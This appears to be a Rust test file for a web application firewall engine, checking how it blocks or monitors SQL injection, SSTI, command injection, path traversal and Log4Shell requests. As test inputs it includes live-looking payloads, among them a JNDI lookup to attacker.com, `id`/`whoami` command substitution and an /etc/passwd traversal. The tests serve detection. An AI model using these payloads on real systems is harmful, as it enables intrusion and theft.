use super::*;

#[test]
fn category_and_stack_monitor_set_helpers() {
    // CategorySet: unknown names ignored, empty default = enforce all.
    let set = CategorySet::from_names(["sqli", "nonsense", "xss"]);
    assert!(set.contains_category(AttackCategory::SqlInjection));
    assert!(set.contains_category(AttackCategory::Xss));
    assert!(!set.contains_category(AttackCategory::CommandInjection));
    assert!(CategorySet::default().is_empty());

    // StackSet::from_names_exact does NOT force GENERIC (unlike
    // from_names), so an empty monitor set means "nothing downgraded".
    let java = StackSet::from_names_exact(["java"]);
    assert!(java.contains(StackSet::JAVA));
    assert!(!java.contains(StackSet::GENERIC));
    assert!(StackSet::from_names(["java"]).contains(StackSet::GENERIC));
    assert!(StackSet::GENERIC.except_generic().is_empty());
    assert!(java.except_generic().intersects(StackSet::JAVA));
    assert!(StackSet::EMPTY.is_empty());
}

#[test]
fn monitored_category_downgrades_block_to_monitor() {
    // Path-segment tautology is a critical SQLi shape that blocks by
    // default via the Stage-1 fast path.
    let r = req("GET", "/a/1' or ''='/b", "");
    assert_eq!(engine().inspect(&r).action, WafAction::Block);

    // With sqli monitored the same request is still detected —
    // aggregate score, [monitored] details — but only Monitor.
    let cfg = WafEngineConfig {
        monitor_categories: CategorySet::from_names(["sqli"]),
        ..WafEngineConfig::default()
    };
    let v = WafEngine::new(&cfg).inspect(&r);
    assert_eq!(v.action, WafAction::Monitor);
    assert_eq!(v.breakdown.block_total, 0);
    assert!(v.breakdown.total > 0);
    assert!(v.details.contains("[monitored]"));
}

#[test]
fn monitored_category_keeps_other_families_blocking() {
    // RCE shapes stay blocking while sqli is downgraded.
    let cfg = WafEngineConfig {
        monitor_categories: CategorySet::from_names(["sqli"]),
        ..WafEngineConfig::default()
    };
    let m = WafEngine::new(&cfg);
    let v = m.inspect(&req("GET", "/ax--exec=`id`--remote", ""));
    assert_eq!(v.action, WafAction::Block);
}

#[test]
fn monitored_stack_downgrades_scoped_hits_only() {
    let cfg = WafEngineConfig {
        monitor_stacks: StackSet::from_names_exact(["java"]),
        ..WafEngineConfig::default()
    };
    let m = WafEngine::new(&cfg);
    // The Java-scoped Log4Shell needle is downgraded…
    let mut r = req("GET", "/", "");
    r.headers
        .push(("User-Agent".into(), "${jndi:ldap://attacker.com/x}".into()));
    let v = m.inspect(&r);
    assert!(matches!(v.action, WafAction::Monitor | WafAction::Pass));
    // …while the language-agnostic SQLi shape still blocks.
    let r = req("GET", "/a/1' or ''='/b", "");
    assert_eq!(m.inspect(&r).action, WafAction::Block);
}

#[test]
fn monitored_ssti_downgrades_expr_hits_at_strict() {
    let cfg = WafEngineConfig {
        level: WafLevel::Strict,
        monitor_categories: CategorySet::from_names(["ssti"]),
        ..WafEngineConfig::default()
    };
    let m = WafEngine::new(&cfg);
    let v = m.inspect(&req(
        "GET",
        "/page",
        "tpl=${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
    ));
    assert!(
        matches!(v.action, WafAction::Monitor | WafAction::Pass),
        "got {:?} details: {}",
        v.action,
        v.details
    );
    // The expr contribution reached the aggregate but not the blocking
    // subset, so the strict RCE gate (PINGWAF-1061) cannot fire on it.
    assert_eq!(v.breakdown.block_rce_score, 0);
}

#[test]
fn blocks_log4shell_in_query() {
    // Regression guard: the benchmark showed this payload shape slipping
    // through, so pin the full-pipeline behavior.
    let e = engine();
    let v = e.inspect(&req(
        "GET",
        "/solr/admin/cores",
        "action=${jndi:ldap://${sys:java.version}.example.com}",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn referer_sqli_is_not_blocked_in_normal() {
    // A Referer quoting an SQL payload is search-result noise, not an
    // injection attempt — it must score, not block.
    let e = engine();
    let mut r = req("GET", "/article", "id=1");
    r.headers.push((
        "Referer".into(),
        "https://google.com/search?q=1' UNION SELECT password FROM users --"
            .into(),
    ));
    let v = e.inspect(&r);
    assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    assert!(matches!(v.action, WafAction::Pass | WafAction::Monitor));
}

#[test]
fn strict_blocks_rce_command_substitution() {
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/login/index.php",
        "login=$(ping${IFS}-nc${IFS}2${IFS}`whoami`.)",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn blocks_traversal_masked_by_prefix_match() {
    // Regression guard: Aho-Corasick consumes non-overlapping matches,
    // so "../" swallowed the "/" that "/etc/passwd" needed. The
    // slash-less variant PT-013 must still fire.
    let e = engine();
    let v =
        e.inspect(&req("GET", "/download", "page=../../../etc/passwd%00.png"));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn blocks_time_based_blind_sqli() {
    // Regression guard: time-based payloads carried only a sev-4 needle
    // and scored 4 — far below the anomaly threshold — so they passed.
    let e = engine();
    let v = e.inspect(&req(
        "GET",
        "/api/login",
        "u=admin';WAITFOR DELAY '0:0:10'--",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn strict_blocks_js_bracket_call() {
    // Bracket-call invocation hides the callee name (often hex-escaped)
    // from keyword needles; caught structurally at Strict.
    let e = strict_engine();
    let v = e.inspect(&req(
        "GET",
        "/render",
        "tpl=parent['eval'](atob('YWxlcnQoMSk='))",
    ));
    assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
}

#[test]
fn normal_passes_plain_bracket_access() {
    // Bracket text alone is not a call — Normal must stay quiet, and the
    // JS-call detector is Strict-only anyway.
    let e = engine();
    let v = e.inspect(&req("GET", "/items", "filter=rows[0].name"));
    assert_eq!(v.action, WafAction::Pass, "details: {}", v.details);
}
